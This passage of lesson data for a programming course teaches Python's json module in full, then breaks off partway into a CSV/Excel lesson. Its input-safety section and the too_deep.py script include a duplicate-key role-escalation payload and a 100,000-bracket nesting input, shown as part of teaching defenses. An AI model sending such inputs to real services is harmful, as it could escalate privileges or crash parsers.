import { lesson } from '../mk.js';

export default {
/* == json-deep == */
'json-deep': lesson({
  min: 28,
  learn: ["Say which Python types JSON does not know, and what happens to them","Write your own types with `default` and read them back with `object_hook`","Keep money exact, and large numbers safe for JavaScript","Refuse NaN, duplicate keys and other surprises","Process a file that does not fit into memory","Decide when a faster library is worth it"],
  met: ["Input", "Operation", "Result"],
  boxes: [["types","Seven types","box","that is all JSON knows"],["out","dumps","trend","default=…"],["in","loads","list","object_hook=…"],["big","Large files","layers","one line, one object"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "There and not quite back", h: "What gets lost on the way?", 
      p: ["`json.loads(json.dumps(order)) == order`: one would like this to be true, and in the first test it often is. Then somebody puts a date into the order, and there is a TypeError. Somebody else uses numbers as keys, and there is no error at all: the keys come back as text. A price of 19.90 comes back as a number with binary dust in it. A tuple has turned into a list. JSON is simple, and that is why everybody uses it, but simple also means poor.",
          "JSON is a text format, made from a part of JavaScript, and today the language in which programs talk to each other: APIs, settings, logs, queues, columns in a database. It knows objects, arrays, strings, numbers, true, false and null. Everything else has to be translated, and both sides must agree on how. This lesson shows where Python translates silently, where it refuses, and how you take the translation into your own hands."],
      c: ["key","JSON knows seven kinds of value. Everything else is an agreement between two programs."], on: ["types"], o: {"mem":{"l":"There and not quite back","c":["{1: \"a\"}, (1, 2)","dumps, then loads","{\"1\": \"a\"}, [1, 2]"],"hl":[2]}},
      f: [["types","mem","good","dumps, then loads"]], note: "json.loads(json.dumps(x)) == x   # not always", m: ["{1: \"a\"}, (1, 2)","dumps, then loads","{\"1\": \"a\"}, [1, 2]"] },
    { tag: "THEORY", n: "What becomes of what?", h: "Which types survive the journey?", 
      p: ["`dict` becomes an object, `list` and `tuple` an array, `str` a string, `int` and `float` a number, `True` becomes `true`, `None` becomes `null`. On the way back an array is always a `list`. The keys of an object are always strings, so Python turns `1` into `\"1\"`, `None` into `\"null\"` and `True` into `\"true\"`, without a word. After loading, `d[1]` is a KeyError. A tuple as a key is a TypeError, unless `skipkeys=True` throws it away silently, which is seldom what you want.",
          "Not known are: `datetime`, `date`, `Decimal`, `set`, `bytes`, `UUID`, dataclasses, and your own classes. An `Enum` depends: an `IntEnum` or `StrEnum` goes through as a number or text, a plain one does not. For all these, `dumps` raises `TypeError: Object of type … is not JSON serializable`. That is the good case, because you notice it. The bad ones are the silent changes: keys, tuples, and subclasses such as `namedtuple`, which become a plain array without names."],
      c: ["key","Loud: `TypeError` for unknown types. Silent: keys become text, tuples become lists."], on: ["types"], o: {"mem":{"l":"What becomes of what?","c":["{1: \"a\", None: \"b\"}","keys must be strings","{\"1\": \"a\", \"null\": \"b\"}"],"hl":[2]}},
      f: [["types","mem","good","keys must be strings"]], note: "TypeError: Object of type datetime is not JSON serializable", m: ["{1: \"a\", None: \"b\"}","keys must be strings","{\"1\": \"a\", \"null\": \"b\"}"],
      table: [["Python","JSON","back in Python"],["dict with int keys","object","keys are str"],["tuple","array","list"],["None","null","None"],["set, Decimal, datetime","TypeError","–"]] },
    { tag: "SOLUTION", n: "default: help for dumps", h: "How do you write a type JSON does not know?", 
      p: ["Hand over a function: `json.dumps(x, default=to_json)`. It is called only for objects that `dumps` cannot handle, and returns something it can: `d.isoformat()` for a date, `str(x)` for a Decimal or a UUID, `sorted(x)` for a set, `dataclasses.asdict(x)` for a dataclass. What is returned is processed in turn, so a dataclass with a date inside needs no extra work. At the end it must `raise TypeError`, or unknown things quietly become `null`.",
          "The short way `default=str` is popular for logs, and dangerous for data. It makes text of everything, also of an object whose text is `<Order object at 0x…>`, and nobody notices until somebody reads it. With `functools.singledispatch` the function becomes extensible: each module registers its own types. The other way is a subclass of `JSONEncoder` with a method `default`, passed as `cls=`. It can do the same; frameworks often want this form."],
      c: ["key","`default` gets what JSON does not know. Last line: `raise TypeError`."], on: ["out"], o: {"mem":{"l":"default: help for dumps","c":["date(2026, 5, 1)","default → isoformat()","\"2026-05-01\""],"hl":[2]}},
      f: [["out","mem","good","default → isoformat()"]], note: "json.dumps(order, default=to_json)", m: ["date(2026, 5, 1)","default → isoformat()","\"2026-05-01\""] },
    { tag: "CONCEPT", n: "object_hook: the way back", h: "How does text become a date again?", 
      p: ["JSON does not say that `\"2026-05-01\"` is a date. It is a string, and nothing else. So the receiver must know it. The best place is not JSON but your model: `Order.from_dict(data)`, or a library such as Pydantic, which turns each field into its type and complains about what does not fit. Then the knowledge about fields stands in one place, and an error names the field.",
          "For general cases there is `object_hook`: a function that gets every finished object, from the inside to the outside, and whose return value takes its place. So you can write a type along with it, `{\"$date\": \"2026-05-01\"}`, and turn it back. Never guess from the look of a string: whoever turns everything that resembles a date into a date also converts article number `2026-05-01`. And `object_pairs_hook` gets the pairs instead of the dictionary; this is how you discover duplicate keys, of which otherwise the last one wins."],
      c: ["key","JSON carries no types. Convert by field in your model, or write the type along with it."], on: ["in"], o: {"mem":{"l":"object_hook: the way back","c":["{\"$date\": \"2026-05-01\"}","object_hook, from inside to outside","date(2026, 5, 1)"],"hl":[2]}},
      f: [["in","mem","good","object_hook, from inside to outside"]], note: "json.loads(text, object_hook=from_json)", m: ["{\"$date\": \"2026-05-01\"}","object_hook, from inside to outside","date(2026, 5, 1)"] },
    { tag: "PROBLEM", n: "Money and long numbers", h: "Why does the price change?", 
      p: ["`json.loads(\"19.90\")` gives a `float`, and floats are binary. The amount `0.1 + 0.2` is not 0.3, and sums of invoices are wrong by a cent. With `parse_float=Decimal` each number with a point is read exactly as it was written. For writing, Decimal is unknown: the usual ways are a string, `\"19.90\"`, or whole cents, `1990`. Both are exact in every language. Agree on one and write it into the documentation of the API.",
          "The other end is large whole numbers. Python reads `9007199254740993` exactly. JavaScript has only floats, and makes 9007199254740992 out of it, which is another customer. Everything above 2⁵³ is in danger, and IDs of some systems are larger. So write long IDs as text; the older API of Twitter, for example, sent an `id_str` beside the `id` for this reason. In Python itself there is another limit: more than 4,300 digits in one whole number is a ValueError, as protection against attacks."],
      c: ["warn","A number in JSON is a float in many languages. Money as text or cents, long IDs as text."], bad: ["types"], o: {"mem":{"l":"Money and long numbers","c":["9007199254740993","JavaScript: float","…992: another customer"],"hl":[2]}},
      f: [["types","mem","bad","JavaScript: float"]], note: "json.loads(text, parse_float=Decimal)", m: ["9007199254740993","JavaScript: float","…992: another customer"] },
    { tag: "CASE", n: "NaN and other surprises", h: "Which “JSON” is none?", 
      p: ["Python writes `NaN` and `Infinity` if a float has such a value, and reads them too. But they do not exist in JSON. The browser on the other side throws an error, and PostgreSQL refuses them. Use `allow_nan=False`: then `dumps` raises a ValueError where the mistake arises. Mostly such a value comes from a division in pandas or NumPy, and should have been `null`.",
          "Not allowed either, though often seen: single quotes, a comma after the last element, comments, and keys without quotes. If somebody sends you `{'a': 1}`, they have used `str(d)` instead of `json.dumps(d)`; `ast.literal_eval` can read it, but the right thing is to repair the sender. `JSONDecodeError` is a ValueError and tells you `lineno`, `colno` and `pos`. An empty answer gives “Expecting value: line 1 column 1 (char 0)”. This is the most frequent message of all, and mostly the server sent an HTML error page or nothing at all."],
      c: ["key","`allow_nan=False` for everything that leaves the house. An error at char 0: look at what really arrived."], on: ["in"], o: {"mem":{"l":"NaN and other surprises","c":["\"\" or \"<html>…\"","json.loads","Expecting value: line 1 column 1 (char 0)"],"hl":[2]}},
      f: [["in","mem","good","json.loads"]], note: "except json.JSONDecodeError as e: print(e.lineno, e.colno, e.msg)", m: ["\"\" or \"<html>…\"","json.loads","Expecting value: line 1 column 1 (char 0)"] },
    { tag: "CONCEPT", n: "Text, bytes and beauty", h: "What do the settings of dumps do?", 
      p: ["By default `dumps` writes only ASCII: `ü` becomes `\\u00fc`. This is correct JSON, but unreadable and longer. `ensure_ascii=False` writes it directly; then you must write the file with `encoding=\"utf-8\"`, as JSON between systems is always UTF-8. `loads` also accepts bytes and recognises the encoding. `json.dump` with a file and `json.dumps` with an s for string: mixing these up is the most common typing error of all.",
          "`indent=2` is for people, `separators=(\",\", \":\")` for the wire, without any blanks. `sort_keys=True` gives the same text for the same content. You need this if you compare files, make a hash or a signature, or want small differences in git. It fails if keys are of different types. On the command line `python -m json file.json` prints it nicely since 3.14; before that it was `python -m json.tool`, which still works. And never write `<script>` blocks with JSON by hand: a `</script>` in a text ends the block."],
      c: ["key","For people `indent=2`, for the wire `separators`, for comparing `sort_keys`."], on: ["out"], o: {"mem":{"l":"Text, bytes and beauty","c":["{\"b\": 1, \"a\": \"ü\"}","sort_keys, ensure_ascii=False, separators","{\"a\":\"ü\",\"b\":1}"],"hl":[2]}},
      f: [["out","mem","good","sort_keys, ensure_ascii=False, separators"]], note: "json.dumps(x, ensure_ascii=False, sort_keys=True, separators=(\",\", \":\"))", m: ["{\"b\": 1, \"a\": \"ü\"}","sort_keys, ensure_ascii=False, separators","{\"a\":\"ü\",\"b\":1}"] },
    { tag: "PROBLEM", n: "A file of ten gigabytes", h: "How do you read what does not fit into memory?", 
      p: ["`json.load(f)` reads the whole file as text, and then builds the whole tree of objects. In a measurement a text of 8 MB with 100,000 small objects became about 38 MB of dictionaries. With ten gigabytes that ends the process. An array cannot be read in pieces with the standard library, because the end only comes at the very end. There are packages for it, such as `ijson`, which gives you one element after the other.",
          "The better way is another arrangement: JSON Lines, also called NDJSON. One complete object per line, no surrounding brackets, no commas between them. Then `for line in f: json.loads(line)` is enough, with the memory of one line. You can append without touching the rest, split the file among several workers, and after a crash only the last line is broken. Logs, exports, data for machine learning and many streaming APIs use it. The one condition: no `indent`, for a line break within an object destroys everything."],
      c: ["warn","`json.load` needs several times the size of the file. One object per line needs one line."], bad: ["big"], o: {"mem":{"l":"A file of ten gigabytes","c":["ten million records","one array: everything at once","JSON Lines: line by line"],"hl":[2]}},
      f: [["big","mem","bad","one array: everything at once"]], note: "for line in f: yield json.loads(line)", m: ["ten million records","one array: everything at once","JSON Lines: line by line"] },
    { tag: "CASE", n: "Several values in one text", h: "What does “Extra data” mean?", 
      p: ["`json.loads('{\"a\": 1}{\"b\": 2}')` raises “Extra data: line 1 column 9 (char 8)”. There is one complete value, and after it more follows. Mostly somebody appended to a file with `json.dump` twice, or two messages arrived from a socket together. `JSONDecoder().raw_decode(text, pos)` helps: it returns the value and the position where it ends. So you can read one after the other.",
          "With a stream, half messages are possible as well. `raw_decode` then raises an error, and you do not know whether the text is wrong or only not complete yet. That is why real protocols have a border: a line break, or the length in front, as in the lesson on sockets. For a language model that sends JSON piece by piece you need a parser that can deal with incomplete text. Build such borders into your own formats from the beginning, since JSON itself has none."],
      c: ["key","`raw_decode` returns value and end. Better still: a clear border between the messages."], on: ["big"], o: {"mem":{"l":"Several values in one text","c":["{\"a\": 1}{\"b\": 2}","raw_decode: value, end at 8","go on from 8"],"hl":[2]}},
      f: [["big","mem","good","raw_decode: value, end at 8"]], note: "value, end = decoder.raw_decode(text, pos)", m: ["{\"a\": 1}{\"b\": 2}","raw_decode: value, end at 8","go on from 8"] },
    { tag: "CASE", n: "Do not trust what comes in", h: "What can go wrong with JSON from outside?", 
      p: ["`json.loads` runs no code; in this respect it is safe, unlike pickle. But it can still hurt you. A body of a gigabyte fills the memory, so limit the size before you read. A hundred thousand opening brackets give a RecursionError, which is not a ValueError and slips past an `except ValueError`. Duplicate keys are read differently by two programs: one checks the first `\"role\"`, the other uses the last. This has been a real security hole.",
          "And above all: valid JSON is not valid data. `data[\"user\"][\"age\"]` fails if a list arrives instead of a dictionary, and the answer is a 500 instead of a 400. So check at the border, with a model such as Pydantic, or with a JSON Schema, and work inside only with real objects. A schema is itself JSON, describes types, required fields and limits, and is what OpenAPI uses to describe an API."],
      c: ["key","Limit the size, catch `RecursionError` too, and check the shape at the border."], on: ["in"], o: {"mem":{"l":"Do not trust what comes in","c":["{\"role\": \"user\", \"role\": \"admin\"}","program A: the first, B: the last","a hole"],"hl":[2]}},
      f: [["in","mem","good","program A: the first, B: the last"]], note: "except (ValueError, RecursionError): return 400", m: ["{\"role\": \"user\", \"role\": \"admin\"}","program A: the first, B: the last","a hole"] },
    { tag: "THEORY", n: "Faster libraries", h: "When is orjson worth it?", 
      p: ["The `json` module is written in C, and in most programs the database takes a hundred times longer. If a profiler shows JSON at the top, there is `orjson`. It is written in Rust and by its own measurements several times as fast; it writes `datetime`, `UUID` and dataclasses directly. The differences: `orjson.dumps` returns `bytes`, not `str`; whole numbers beyond 64 bits are an error; instead of parameters there are options; NaN becomes `null`.",
          "`msgspec` goes further: you describe the shape as a class, and it decodes directly into it and checks it at the same time, without the detour over a dictionary. Frameworks such as FastAPI already use a quick library inside, since Pydantic’s core is written in Rust. Before you change anything, measure with your own data. Often sending less helps more: do not transfer fields that nobody needs, and compress with gzip, because the repeated keys of JSON shrink wonderfully."],
      c: ["key","Measure first. Less data and gzip often help more than another library."], on: ["big"], o: {"mem":{"l":"Faster libraries","c":["json: str, many parameters","orjson: bytes, options, dates built in","the same text, faster"],"hl":[2]}},
      f: [["big","mem","good","orjson: bytes, options, dates built in"]], note: "orjson.dumps(x)   # returns bytes", m: ["json: str, many parameters","orjson: bytes, options, dates built in","the same text, faster"],
      table: [["Library","Strength"],["json","always there, streams of pairs, hooks"],["orjson","speed, dates and UUIDs"],["msgspec","shape and check in one step"]] },
    { tag: "CASE", n: "JSON as a file", h: "What must you watch when saving?", 
      p: ["A small program likes to store its settings or state as JSON. Three rules. Write `encoding=\"utf-8\"`, or a Windows computer with an old Python uses another encoding. Do not write directly into the old file: `open(…, \"w\")` empties it at once, and a crash or a date in the data, which only raises an error in the middle, leaves half a file. So first `text = json.dumps(…)`, then into a temporary file, then `os.replace`.",
          "Third: put a version number into it. `{\"version\": 2, \"items\": […]}` costs nothing today, and next year it is the only way to recognise and convert old files. Read tolerantly: ignore unknown fields, and give missing ones a value. And notice when JSON is no longer enough: if two processes write, or you change one record among a hundred thousand, SQLite is the better file. For settings that people edit, TOML is friendlier, because it allows comments."],
      c: ["key","`dumps` first, then a temporary file, then `os.replace`. And a version number from the start."], on: ["out"], o: {"mem":{"l":"JSON as a file","c":["json.dump into the open file","error in the middle","half a file, the old one gone"],"hl":[2]}},
      f: [["out","mem","good","error in the middle"]], note: "text = json.dumps(state); tmp.write_text(text, encoding=\"utf-8\"); os.replace(tmp, path)", m: ["json.dump into the open file","error in the middle","half a file, the old one gone"] },
    { tag: "INTERVIEW", n: "Asked in interviews", h: "“How do you serialize a datetime?”", 
      p: ["“JSON has no type for dates, so I choose a text form: ISO 8601 in UTC, with the offset, `2026-05-01T10:00:00+00:00`. For writing I hand `default` to `json.dumps`, and at its end I raise a TypeError for everything unknown. For reading I convert by field in my model, not by the look of the string.” Then add the trap: a `datetime` without a time zone gives a text without an offset, and the receiver takes it for his own local time.",
          "Typical follow-ups: “What does Python do with int keys?” They become text. “How do you send money?” As a string or in cents. “A file with 50 GB?” JSON Lines, or a streaming parser. “What is the difference between `dump` and `dumps`?” File and string. “Is `json.loads` safe?” It runs no code, but limit size and depth, and check the shape. Whoever adds one own experience to it, such as the lost precision of an ID in JavaScript, leaves a good impression."],
      c: ["key","ISO 8601 with offset, `default` for writing, the model for reading."], on: ["out"], o: {"mem":{"l":"Asked in interviews","c":["datetime.now(UTC)","isoformat()","\"2026-05-01T10:00:00+00:00\""],"hl":[2]}},
      f: [["out","mem","good","isoformat()"]], note: "datetime.fromisoformat(\"2026-05-01T10:00:00+00:00\")", m: ["datetime.now(UTC)","isoformat()","\"2026-05-01T10:00:00+00:00\""] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["JSON knows seven kinds of value. Unknown types raise a TypeError, and `default` translates them; keys and tuples change silently. Reading back is the task of your model, or of `object_hook` if the type is written along with it. Money as a string or in cents, with `parse_float=Decimal`; long IDs as text. `allow_nan=False` for everything that goes to others.",
          "Large amounts one object per line, never one huge array. Files through a temporary file and `os.replace`, in UTF-8, with a version number. From outside: limit the size, catch RecursionError, check the shape. An error at char 0 means that no JSON arrived at all. And only when the profiler says so, a faster library. If you compare or sign texts, sort the keys and fix the separators, for the same content can be written in many ways."],
      c: ["key","Decide the translation yourself, on both sides, and check at the border."], on: ["types"], o: {"mem":{"l":"The rules","c":["value","which of the seven types?","default, model, test there and back"],"hl":[2]}},
      f: [["types","mem","good","which of the seven types?"]], note: "assert Order.from_json(order.to_json()) == order", m: ["value","which of the seven types?","default, model, test there and back"],
      table: [["Need","Setting"],["own types","default, object_hook"],["exact numbers","parse_float=Decimal"],["strict JSON","allow_nan=False"],["same text each time","sort_keys, separators"]] },
  ],
  code: { title: 'PYTHON', name: "there_and_back.py", src: `import json
from collections import namedtuple
from decimal import Decimal
from enum import Enum, StrEnum

def trip(x):
    return json.loads(json.dumps(x))

for x in [{1: "a", None: "b"}, (1, 2), True, 1.0, "ü"]:
    print(f"{x!r:22} → {json.dumps(x):28} → {trip(x)!r}{'' if trip(x) == x else '   changed!'}")

Point = namedtuple("Point", "x y")
class Color(Enum):
    RED = "red"
class Size(StrEnum):
    SMALL = "small"
print("namedtuple:", json.dumps(Point(1, 2)), "| StrEnum:", json.dumps(Size.SMALL))
for bad in ({1, 2}, Decimal("1.10"), Color.RED, b"x", {(1, 2): "x"}):
    try:
        json.dumps(bad)
    except TypeError as e:
        print("TypeError:", e)

print("money:", json.loads("[0.1, 0.2]"), sum(json.loads("[0.1, 0.2]")), "|", sum(json.loads("[0.1, 0.2]", parse_float=Decimal)))
big = 9007199254740993
print("as a float, like JavaScript:", int(float(big)), "instead of", big)
print("duplicate keys:", json.loads('{"role": "user", "role": "admin"}'))

def no_doubles(pairs):
    keys = [k for k, _ in pairs]
    if len(keys) != len(set(keys)):
        raise ValueError(f"duplicate key in {keys}")
    return dict(pairs)

for text in ("", "{'a': 1}", '{"a" 1}', '[1, 2', '{"a": 1}{"b": 2}', '{"r": 1, "r": 2}'):
    try:
        json.loads(text, object_pairs_hook=no_doubles)
    except json.JSONDecodeError as e:
        print(f"{text!r:20} line {e.lineno} column {e.colno}: {e.msg}")
    except ValueError as e:
        print(f"{text!r:20} {e}")
print("not JSON:", json.dumps([float("nan"), float("inf")]))
try:
    json.dumps(float("nan"), allow_nan=False)
except ValueError as e:
    print("strict: ValueError")`, out: `{1: 'a', None: 'b'}    → {"1": "a", "null": "b"}      → {'1': 'a', 'null': 'b'}   changed!
(1, 2)                 → [1, 2]                       → [1, 2]   changed!
True                   → true                         → True
1.0                    → 1.0                          → 1.0
'ü'                    → "\\u00fc"                     → 'ü'
namedtuple: [1, 2] | StrEnum: "small"
TypeError: Object of type set is not JSON serializable
TypeError: Object of type Decimal is not JSON serializable
TypeError: Object of type Color is not JSON serializable
TypeError: Object of type bytes is not JSON serializable
TypeError: keys must be str, int, float, bool or None, not tuple
money: [0.1, 0.2] 0.30000000000000004 | 0.3
as a float, like JavaScript: 9007199254740992 instead of 9007199254740993
duplicate keys: {'role': 'admin'}
''                   line 1 column 1: Expecting value
"{'a': 1}"           line 1 column 2: Expecting property name enclosed in double quotes
'{"a" 1}'            line 1 column 6: Expecting ':' delimiter
'[1, 2'              line 1 column 6: Expecting ',' delimiter
'{"a": 1}{"b": 2}'   line 1 column 9: Extra data
'{"r": 1, "r": 2}'   duplicate key in ['r', 'r']
not JSON: [NaN, Infinity]
strict: ValueError
` },
  codes: [{ title: 'PYTHON', name: "own_types.py", src: `import json
from dataclasses import asdict, dataclass, field, is_dataclass
from datetime import UTC, date, datetime
from decimal import Decimal
from functools import singledispatch
from uuid import UUID

@singledispatch
def to_json(x):                                          # called only for what JSON does not know
    if is_dataclass(x):
        return asdict(x)
    raise TypeError(f"Object of type {type(x).__name__} is not JSON serializable")

to_json.register(date, lambda d: d.isoformat())          # datetime is a subclass of date
to_json.register(Decimal, str)
to_json.register(UUID, str)
to_json.register(set, sorted)

@dataclass
class Order:
    id: UUID
    total: Decimal
    placed: datetime
    tags: set[str] = field(default_factory=set)

    @classmethod
    def from_json(cls, text):                            # the model knows the types of its fields
        d = json.loads(text)
        return cls(UUID(d["id"]), Decimal(d["total"]), datetime.fromisoformat(d["placed"]), set(d.get("tags", ())))

order = Order(UUID(int=7), Decimal("19.90"), datetime(2026, 5, 1, 10, tzinfo=UTC), {"new", "gift"})
text = json.dumps(order, default=to_json, indent=2)
print(text)
print("there and back:", Order.from_json(text) == order)
try:
    json.dumps({"x": object()}, default=to_json)
except TypeError as e:
    print("unknown:", e)
print("default=str hides it:", json.dumps({"x": object()}, default=str)[:16] + "…")

def mark(x):                                             # write the type along with the value
    if isinstance(x, date):
        return {"$date": x.isoformat()}
    raise TypeError(type(x).__name__)

def unmark(d):
    return date.fromisoformat(d["$date"]) if d.keys() == {"$date"} else d
sent = json.dumps({"due": date(2026, 5, 1), "article": "2026-05-01"}, default=mark)
print(sent)
print(json.loads(sent, object_hook=unmark))

calls = []
json.loads('{"a": {"b": {}}, "c": {}}', object_hook=lambda d: calls.append(list(d)) or d)
print("object_hook, from inside to outside:", calls)
a, b = {"b": 1, "a": "ü"}, {"a": "ü", "b": 1}
same = lambda x: json.dumps(x, ensure_ascii=False, sort_keys=True, separators=(",", ":"))
print("same content, same text:", same(a), same(a) == same(b), "| normal:", json.dumps(a))`, out: `{
  "id": "00000000-0000-0000-0000-000000000007",
  "total": "19.90",
  "placed": "2026-05-01T10:00:00+00:00",
  "tags": [
    "gift",
    "new"
  ]
}
there and back: True
unknown: Object of type object is not JSON serializable
default=str hides it: {"x": "<object o…
{"due": {"$date": "2026-05-01"}, "article": "2026-05-01"}
{'due': datetime.date(2026, 5, 1), 'article': '2026-05-01'}
object_hook, from inside to outside: [[], ['b'], [], ['a', 'c']]
same content, same text: {"a":"ü","b":1} True | normal: {"b": 1, "a": "\\u00fc"}
` }, { title: 'PYTHON', name: "lines_and_files.py", src: `import json
import os
import tempfile
from pathlib import Path

folder = Path(tempfile.mkdtemp())
log = folder / "events.jsonl"

with log.open("w", encoding="utf-8") as f:
    for i in range(5):
        f.write(json.dumps({"id": i, "text": "line\\nbreak"}) + "\\n")      # \\n inside is written as \\\\n
with log.open("a", encoding="utf-8") as f:
    f.write('{"id": 5, "te')                             # the program crashed here

def read_lines(path):
    with path.open(encoding="utf-8") as f:
        for number, line in enumerate(f, 1):
            if not line.strip():
                continue
            try:
                yield json.loads(line)
            except json.JSONDecodeError as e:
                print(f"line {number} is broken: {e.msg}")
print("sum of the ids:", sum(e["id"] for e in read_lines(log)))

def values(text):                                        # several values without a border
    decoder, pos = json.JSONDecoder(), 0
    while pos < len(text):
        value, pos = decoder.raw_decode(text, pos)
        yield value
        while pos < len(text) and text[pos].isspace():
            pos += 1
print("one after the other:", list(values('{"a": 1}{"b": 2} [3] 4')))

def save(path, state):
    text = json.dumps(state, ensure_ascii=False, indent=2)                # an error happens here, not in the file
    tmp = path.with_suffix(".tmp")
    tmp.write_text(text, encoding="utf-8")
    os.replace(tmp, path)

state = folder / "state.json"
save(state, {"version": 2, "town": "Köln"})
try:
    save(state, {"version": 2, "town": "Köln", "when": {1, 2}})
except TypeError as e:
    print("not saved:", e)
print("the old file is still whole:", json.loads(state.read_text(encoding="utf-8")))

state.write_text("", encoding="utf-8")
with state.open("w", encoding="utf-8") as f:             # the careless way
    try:
        json.dump({"version": 2, "when": {1, 2}}, f)
    except TypeError:
        pass
print("the careless way leaves:", repr(state.read_text(encoding="utf-8")))

for p in folder.iterdir():
    p.unlink()
folder.rmdir()`, out: `line 6 is broken: Unterminated string starting at
sum of the ids: 10
one after the other: [{'a': 1}, {'b': 2}, [3], 4]
not saved: Object of type set is not JSON serializable
the old file is still whole: {'version': 2, 'town': 'Köln'}
the careless way leaves: '{"version": 2, "when": '
` }, { title: 'PYTHON', name: "too_deep.py", local: "in the browser such a deep text stops the whole interpreter", src: `import json

deep = "[" * 100_000
try:
    json.loads(deep)
except ValueError:
    print("ValueError")
except RecursionError:
    print("RecursionError: not a ValueError")

shallow = "[" * 1000 + "]" * 1000                        # a thousand levels are no problem
print("1,000 levels:", len(json.loads(shallow)), "element")`, out: `RecursionError: not a ValueError
1,000 levels: 1 element
` }],
  quiz: [["What does `json.loads(json.dumps({1: \"a\"}))` give?",["{1: 'a'}","A TypeError","{'1': 'a'}"],2,"Keys of a JSON object are always strings, and nothing turns them back."],["When is the function in `default=` called?",["For every value","Only for objects that JSON does not know","Only for dictionaries"],1,"That is why you cannot use it to change a tuple or an int key."],["How do you store ten million records so that you can read them with little memory?",["One JSON object per line","One large array","One array with indent=2"],0,"Each line is a complete value. You can append, split and skip a broken line."]],
  cheat: ["Changed silently: int keys → text, tuple → list, namedtuple → list. Loud: `TypeError` for set, Decimal, datetime.","`json.dumps(x, default=f)`: f translates unknown types, at the end `raise TypeError`.","`json.loads(s, object_hook=f)` for each object, `object_pairs_hook` for duplicate keys, `parse_float=Decimal`.","Strict: `allow_nan=False`. Same text each time: `sort_keys=True, separators=(\",\", \":\")`.","Money as text or cents. IDs above 2⁵³ as text. Dates: ISO 8601 with offset.","Large: JSON Lines, `for line in f: json.loads(line)`. Several values: `raw_decode`.","Save: `dumps` first, temporary file, `os.replace`, UTF-8, version number.","From outside: limit the size, `except (ValueError, RecursionError)`, check the shape."],
}),
/* == end json-deep == */
/* == csv-excel == */
'csv-excel': lesson({
  min: 26,
  learn: ["Read CSV without `split`, and say why","Handle dialects, encodings and the byte order mark","Turn text columns into types and report bad rows by line","Protect people from formulas in exported files","Read and write Excel files with openpyxl","Choose between CSV, Excel and Parquet"],
  met: ["Input", "Operation", "Result"],
  boxes: [["file","The file","doc","text, or a zip"],["rules","Dialect","gear","separator, quotes"],["rows","Rows","list","dicts of text"],["person","The reader","user","opens it in Excel"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "The most common format in the world", h: "Why is a comma not enough?", 
      p: ["Accounting sends a list of customers. It looks harmless: a line per customer, a comma between the values. So `line.split(\",\")`, and done. It works until the first customer is called `Miller, Smith & Co`. Then all columns move by one, and the street stands where the town should be. Next month somebody saves the list with a German Excel, and there are semicolons instead of commas, and `ü` has become `Ã¼`.",
          "CSV means “comma-separated values”, but it is less a format than a habit. There is a description, RFC 4180, but programs do as they please: other separators, other quotes, other encodings, with or without a header. The file does not say what applies. So this lesson is about three things: reading by the rules with the `csv` module, finding out what the rules are, and dealing with the program at which almost every CSV ends up, namely Excel."],
      c: ["key","Never `split(\",\")`. A comma can stand inside a value."], on: ["file"], o: {"mem":{"l":"The most common format in the world","c":["7,\"Miller, Smith & Co\",Bonn","split: four pieces","csv: three values"],"hl":[2]}},
      f: [["file","mem","good","split: four pieces"]], note: "for row in csv.reader(f): ...", m: ["7,\"Miller, Smith & Co\",Bonn","split: four pieces","csv: three values"] },
    { tag: "CONCEPT", n: "Quotes and line breaks", h: "What are the rules inside a line?", 
      p: ["If a value contains the separator, a quote or a line break, it stands in double quotes. A quote within it is doubled: `\"say \"\"hi\"\"\"` means `say \"hi\"`. And because a line break is allowed in a value, a row is not the same as a line of the file. That is why `for line in f` with your own splitting can never be right, and why `wc -l` counts wrongly. The `csv` module knows all this, in both directions.",
          "Open the file with `newline=\"\"`, for reading and for writing. The module looks after the line ends itself, and writes `\\r\\n`, as the RFC says. Without `newline=\"\"`, Windows makes `\\r\\r\\n` of it, and there is an empty row after each row. This is probably the most frequently asked question about the module. When reading, line breaks within values would be changed. The writer sets quotes only where necessary; `None` becomes an empty value and is no longer distinguishable from an empty text."],
      c: ["warn","Always `open(…, newline=\"\")`. Otherwise there are empty rows on Windows."], bad: ["rules"], o: {"mem":{"l":"Quotes and line breaks","c":["a value with a line break","in quotes, over two lines","one row"],"hl":[2]}},
      f: [["rules","mem","bad","in quotes, over two lines"]], note: "with open(path, newline=\"\", encoding=\"utf-8\") as f:", m: ["a value with a line break","in quotes, over two lines","one row"] },
    { tag: "SOLUTION", n: "Rows with names", h: "How do you avoid row[7]?", 
      p: ["`csv.DictReader(f)` takes the first row as names and gives a dictionary for each further one. `row[\"town\"]` is readable and survives when somebody adds a column in the middle. Look at the ends: if a row is too short, the missing values are `None`; if it is too long, the rest lies as a list under the key `None`. Both mean that something is wrong, and both happen without an error. Empty lines are skipped.",
          "For writing there is `DictWriter(f, fieldnames=[…])` with `writeheader()`. An unknown key raises a ValueError, which protects you from typing errors; `extrasaction=\"ignore\"` turns it off if you want only a selection. Check the header before you read the rows: are all needed columns there? People write `Town ` with a blank or `TOWN`. So clean the names once, `name.strip().lower()`, and report missing ones immediately with their names, not with a KeyError in row 5,000."],
      c: ["key","`DictReader` for names. Check the header first. Key `None` = row too long, value `None` = too short."], on: ["rows"], o: {"mem":{"l":"Rows with names","c":["header id,town and row 1","DictReader","{\"id\": \"1\", \"town\": None}"],"hl":[2]}},
      f: [["rows","mem","good","DictReader"]], note: "missing = {\"id\", \"town\"} - set(reader.fieldnames or ())", m: ["header id,town and row 1","DictReader","{\"id\": \"1\", \"town\": None}"] },
    { tag: "PROBLEM", n: "Everything is text", h: "Where do the types come from?", 
      p: ["CSV has no types. `\"5\" + \"5\"` is `\"55\"`, and `row[\"active\"]` with the value `\"False\"` counts as true, since it is a text that is not empty. So convert each column on purpose: `int`, `Decimal`, `date.fromisoformat`. The postcode `01067` and the telephone number stay text, though they look like numbers; whoever turns them into an `int` loses the zero at the front. pandas guesses types by itself, and does exactly this, unless you say `dtype=str`.",
          "One bad row among ten thousand should not end the import, nor disappear silently. So collect: good rows into one list, mistakes with line number, column and reason into another. `reader.line_num` gives you the line in the file, also with line breaks in values. At the end decide: all or nothing, or import the good ones and send back the rest. Discuss this with the people who send the file, before the first import and not after it."],
